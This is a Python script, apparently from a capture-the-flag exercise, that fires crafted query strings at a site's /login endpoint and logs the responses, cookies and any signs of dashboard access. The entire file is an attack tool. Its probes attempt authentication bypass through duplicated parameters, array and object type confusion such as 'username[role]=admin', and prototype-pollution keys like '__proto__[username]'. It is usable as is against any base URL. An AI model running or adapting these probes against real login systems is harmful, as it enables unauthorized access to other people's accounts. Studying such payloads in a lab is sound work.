#!/usr/bin/env python3
import argparse
import json
import re
import urllib.request
from http.cookiejar import CookieJar


def fetch(base, raw_query):
    cj = CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPRedirectHandler())
    url = base.rstrip("/") + "/login?" + raw_query
    req = urllib.request.Request(url, headers={"User-Agent": "codex-ctf-query-type/1.0"})
    try:
        with opener.open(req, timeout=10) as r:
            body = r.read().decode("utf-8", "replace")
            return {"status": r.status, "url": r.geturl(), "headers": dict(r.headers.items()), "body": body, "cookies": [c.name + "=" + c.value for c in cj]}
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", "replace")
        return {"status": e.code, "url": url, "headers": dict(e.headers.items()), "body": body, "cookies": [c.name + "=" + c.value for c in cj]}
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e), "url": url, "cookies": [c.name + "=" + c.value for c in cj]}


def summarize(body):
    err = re.search(r'<p class="error">(.*?)</p>', body, re.S)
    pre = re.search(r"<pre>(.*?)</pre>", body, re.S)
    title = re.search(r"<title>(.*?)</title>", body, re.S)
    return {
        "title": re.sub(r"\s+", " ", title.group(1)).strip() if title else "",
        "error_text": re.sub(r"\s+", " ", err.group(1)).strip() if err else "",
        "pre": re.sub(r"\s+", " ", pre.group(1)).strip()[:500] if pre else "",
        "has_stack": any(x in body for x in ["TypeError", "ReferenceError", "at ", "Error:"]),
        "has_dashboard": "Realtime" in body or "dashboard" in body.lower(),
        "len": len(body),
    }


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", default="live_query_type_probe.json")
    args = ap.parse_args()
    probes = [
        "username=reader&password=reader&username=whale",
        "username=whale&username=reader&password=reader",
        "username=reader&password=reader&password=whalepw",
        "username[]=reader&password=reader",
        "username=reader&password[]=reader",
        "username[role]=admin&password=reader",
        "username=reader&password[role]=admin",
        "__proto__[username]=reader&username=reader&password=reader",
        "constructor[prototype][username]=reader&username=reader&password=reader",
        "username=toString&password=reader",
    ]
    transcript = []
    for q in probes:
        res = fetch(args.base, q)
        res["summary"] = summarize(res.get("body", ""))
        transcript.append({"query": q, "result": res})
        print(q, "->", res.get("status", res.get("error")), res["summary"], "cookies", res.get("cookies"))
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump({"base": args.base, "transcript": transcript}, f, indent=2, sort_keys=True)


if __name__ == "__main__":
    main()
